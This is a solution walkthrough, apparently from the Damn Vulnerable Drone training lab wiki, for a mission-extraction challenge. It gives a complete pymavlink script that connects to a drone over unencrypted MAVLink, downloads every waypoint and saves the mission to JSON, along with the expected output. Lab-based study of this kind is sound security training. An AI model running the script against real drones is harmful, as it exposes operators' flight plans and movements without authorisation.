# Mission Extraction

**Category:** Exfiltration

**Tagline:** *Extracting and reconstructing a drone's full flight mission via MAVLink.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Mission-Extraction)

---

## Description

Mission extraction involves retrieving the list of uploaded waypoints and mission commands from a drone's flight controller. This allows the attacker to understand intended navigation paths, objectives, and behaviors. Since many drones use unencrypted MAVLink, this data can often be pulled directly from the control channel using pymavlink.

---

## Resources

- [pymavlink](https://pypi.org/project/pymavlink/)
- [MAVLink Mission Protocol](https://mavlink.io/en/services/mission.html)

---

## Solution Guide

### Step 1. Setup pymavlink

```bash
sudo apt update
sudo apt install python3-pip
pip3 install pymavlink
```

### Step 2. Create the Mission Extraction Script

Create a script named `extract_mission.py`:

```python
from pymavlink import mavutil
import json

def extract_mission(target_ip, target_port):
    # Connect to the drone
    master = mavutil.mavlink_connection(f'tcp:{target_ip}:{target_port}')
    master.wait_heartbeat()
    print(f"Connected to system {master.target_system}")

    # Request mission item count
    master.mav.mission_request_list_send(master.target_system, master.target_component)
    msg = master.recv_match(type='MISSION_COUNT', blocking=True, timeout=10)
    if not msg:
        print("No mission found")
        return

    count = msg.count
    print(f"Mission has {count} items")

    mission_items = []
    for i in range(count):
        # Request each item
        master.mav.mission_request_int_send(
            master.target_system,
            master.target_component,
            i
        )
        item = master.recv_match(type='MISSION_ITEM_INT', blocking=True, timeout=5)
        if item:
            waypoint = {
                'seq': item.seq,
                'frame': item.frame,
                'command': item.command,
                'lat': item.x / 1e7,
                'lon': item.y / 1e7,
                'alt': item.z,
                'autocontinue': item.autocontinue
            }
            mission_items.append(waypoint)
            print(f"WP {i}: lat={waypoint['lat']:.6f}, lon={waypoint['lon']:.6f}, alt={waypoint['alt']}m")

    # Save to file
    with open('extracted_mission.json', 'w') as f:
        json.dump(mission_items, f, indent=2)
    print(f"\nMission saved to extracted_mission.json ({len(mission_items)} waypoints)")
    return mission_items

if __name__ == '__main__':
    extract_mission('10.13.0.3', 5760)
```

### Step 3. Run the Script

```bash
python3 extract_mission.py
```

### Expected Output

```json
[
  {"seq": 0, "frame": 0, "command": 16, "lat": 37.774929, "lon": -122.419416, "alt": 0.0},
  {"seq": 1, "frame": 3, "command": 16, "lat": 37.775000, "lon": -122.420000, "alt": 50.0},
  {"seq": 2, "frame": 3, "command": 16, "lat": 37.776000, "lon": -122.419000, "alt": 50.0}
]
```
